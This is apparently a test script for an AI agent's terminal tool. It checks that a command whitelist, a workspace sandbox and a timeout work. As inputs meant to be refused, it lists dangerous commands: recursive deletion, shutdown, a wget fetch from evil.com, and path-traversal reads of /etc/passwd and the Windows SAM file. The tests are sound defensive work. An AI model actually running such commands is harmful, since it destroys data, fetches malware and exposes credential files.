"""
TerminalTool 测试脚本
用于验证安全机制是否正常工作
"""

import sys
import os

# 添加项目根目录到Python路径
sys.path.insert(0, os.path.join(os.path.dirname(__file__), '..', '..'))

from backend.src.tools.terminalTool import TerminalTool, create_terminal_tool


def test_basic_functionality():
    """测试基本功能"""
    print("\n" + "="*60)
    print("📋 测试1: 基本功能")
    print("="*60)

    # 创建工具实例（使用临时工作目录）
    import tempfile
    with tempfile.TemporaryDirectory() as tmpdir:
        terminal = create_terminal_tool(workspace=tmpdir, timeout=10)

        # 测试1: 查看工具信息
        print("\n✅ 测试 info 操作:")
        result = terminal.run({"action": "info"})
        print(result[:200])

        # 测试2: 查看当前目录
        print("\n✅ 测试 pwd 操作:")
        result = terminal.run({"action": "pwd"})
        print(result)

        # 测试3: 列出文件
        print("\n✅ 测试 ls/dir 命令:")
        result = terminal.run({"command": "ls" if terminal.os_type == "linux" else "dir", "action": "run"})
        print(result)

        return terminal


def test_security_command_whitelist():
    """测试命令白名单"""
    print("\n" + "="*60)
    print("🔒 测试2: 命令白名单安全机制")
    print("="*60)

    import tempfile
    with tempfile.TemporaryDirectory() as tmpdir:
        terminal = create_terminal_tool(workspace=tmpdir)

        # 测试危险命令
        dangerous_commands = [
            "rm -rf /tmp",
            "rm file.txt",
            "del file.txt",
            "mv file1 file2",
            "cp file1 file2",
            "chmod 777 file",
            "shutdown -h now",
            "wget http://evil.com/malware",
        ]

        for cmd in dangerous_commands:
            print(f"\n❌ 测试危险命令: {cmd}")
            result = terminal.run({"command": cmd, "action": "run"})
            # 检查是否被拒绝
            if "❌" in result or "不允许" in result:
                print(f"   ✅ 正确拒绝: {result.split(chr(10))[0]}")
            else:
                print(f"   ⚠️ 未被拒绝（结果）: {result[:100]}")


def test_security_path_sandbox():
    """测试工作目录沙箱"""
    print("\n" + "="*60)
    print("🔒 测试3: 工作目录沙箱机制")
    print("="*60)

    import tempfile
    with tempfile.TemporaryDirectory() as tmpdir:
        terminal = create_terminal_tool(workspace=tmpdir)

        # 测试访问工作目录外的路径
        if terminal.os_type == "linux":
            test_paths = [
                "/etc/passwd",
                "../../../etc/passwd",
                "/etc/hosts",
            ]
        else:
            test_paths = [
                "C:\\Windows\\System32\\drivers\\etc\\hosts",
                "..\\..\\Windows\\System32\\config\\SAM",
            ]

        for path in test_paths:
            cmd = f"cat {path}" if terminal.os_type == "linux" else f"type {path}"
            print(f"\n❌ 测试越权访问: {cmd}")
            result = terminal.run({"command": cmd, "action": "run"})
            if "❌" in result or "不允许" in result:
                print(f"   ✅ 正确拒绝: {result.split(chr(10))[0]}")
            else:
                print(f"   ⚠️ 未被拒绝: {result[:100]}")


def test_timeout():
    """测试超时控制"""
    print("\n" + "="*60)
    print("⏱️ 测试4: 超时控制")
    print("="*60)

    import tempfile
    with tempfile.TemporaryDirectory() as tmpdir:
        terminal = create_terminal_tool(workspace=tmpdir, timeout=3)

        # 测试超时命令
        if terminal.os_type == "linux":
            cmd = "sleep 10"
        else:
            cmd = "timeout /t 10"

        print(f"\n⏱️ 测试超时命令: {cmd} (超时3秒)")
        result = terminal.run({"command": cmd, "action": "run"})
        if "超时" in result:
            print(f"   ✅ 正确超时: {result}")
        else:
            print(f"   ⚠️ 未超时: {result[:100]}")


def test_safe_commands():
    """测试安全命令"""
    print("\n" + "="*60)
    print("✅ 测试5: 正常安全命令")
    print("="*60)

    import tempfile
    with tempfile.TemporaryDirectory() as tmpdir:
        # 创建一些测试文件
        with open(os.path.join(tmpdir, "test.txt"), "w") as f:
            f.write("Hello PCR\nHello DNA\nHello RNA\n")

        terminal = create_terminal_tool(workspace=tmpdir)

        if terminal.os_type == "linux":
            safe_commands = [
                ("cat test.txt", "查看文件内容"),
                ("head -2 test.txt", "查看前2行"),
                ("wc -l test.txt", "统计行数"),
                ("grep -c PCR test.txt", "搜索统计"),
            ]
        else:
            safe_commands = [
                ("type test.txt", "查看文件内容"),
                ("findstr PCR test.txt", "搜索内容"),
            ]

        for cmd, desc in safe_commands:
            print(f"\n✅ 测试 {desc}: {cmd}")
            result = terminal.run({"command": cmd, "action": "run"})
            print(f"   结果: {result[:200]}")


def main():
    """主测试函数"""
    print("🖥️  TerminalTool 安全测试套件")
    print("="*60)

    try:
        test_basic_functionality()
        test_security_command_whitelist()
        test_security_path_sandbox()
        test_timeout()
        test_safe_commands()

        print("\n" + "="*60)
        print("✅ 所有测试完成！")
        print("="*60)
    except Exception as e:
        print(f"\n❌ 测试失败: {e}")
        import traceback
        traceback.print_exc()


if __name__ == "__main__":
    main()
